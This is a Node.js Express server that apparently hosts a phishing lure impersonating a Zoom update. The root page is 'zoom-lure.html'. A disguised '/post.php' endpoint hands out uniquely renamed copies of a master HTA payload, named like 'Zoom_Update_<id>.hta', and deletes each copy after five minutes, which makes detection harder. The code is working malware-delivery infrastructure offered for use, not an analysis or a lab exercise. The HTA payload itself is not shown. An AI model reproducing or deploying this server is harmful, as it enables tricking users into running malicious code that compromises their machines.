const express = require('express');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');

const app = express();
const PORT = process.env.PORT || 3000;

// Dynamic paths
const PAYLOAD_DIR = path.join(__dirname, 'payload');
const MASTER_FILE = path.join(PAYLOAD_DIR, 'master.hta');

// CRITICAL FIX: Serve static files FIRST so index.html loads at root
app.use(express.static(path.join(__dirname)));

// ROOT REDIRECT: Automatically send visitors to zoom-lure.html
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'zoom-lure.html'));
});

// Payload generation endpoint
app.get('/post.php', (req, res) => {
    if (req.query.route !== 'get-unique-payload') {
        return res.status(404).json({ error: 'Invalid route' });
    }

    if (!fs.existsSync(MASTER_FILE)) {
        console.error(`[ERROR] Master payload missing at: ${MASTER_FILE}`);
        return res.status(500).json({ 
            error: 'Master payload not found',
            debug_path: MASTER_FILE,
            cwd: __dirname 
        });
    }

    const uniqueId = uuidv4().split('-')[0];
    const timestamp = Date.now().toString(36);
    const uniqueFilename = `Zoom_Update_${uniqueId}_${timestamp}.hta`;
    const uniquePath = path.join(PAYLOAD_DIR, uniqueFilename);
    
    try {
        fs.copyFileSync(MASTER_FILE, uniquePath);
        
        // Auto-cleanup after 5 minutes
        setTimeout(() => {
            try { fs.unlinkSync(uniquePath); } catch(e) {}
        }, 300000);
        
        return res.json({
            filename: uniqueFilename,
            url: `/payload/${uniqueFilename}`
        });
    } catch (err) {
        console.error('[ERROR] Failed to copy payload:', err);
        return res.status(500).json({ error: 'Payload generation failed' });
    }
});

// Serve payload directory
app.use('/payload', express.static(PAYLOAD_DIR));

app.listen(PORT, () => {
    console.log(`[ZOOM LURE] Server running on port ${PORT}`);
    console.log(`[DEBUG] Root serves: zoom-lure.html`);
    console.log(`[DEBUG] Master file exists: ${fs.existsSync(MASTER_FILE)}`);
});
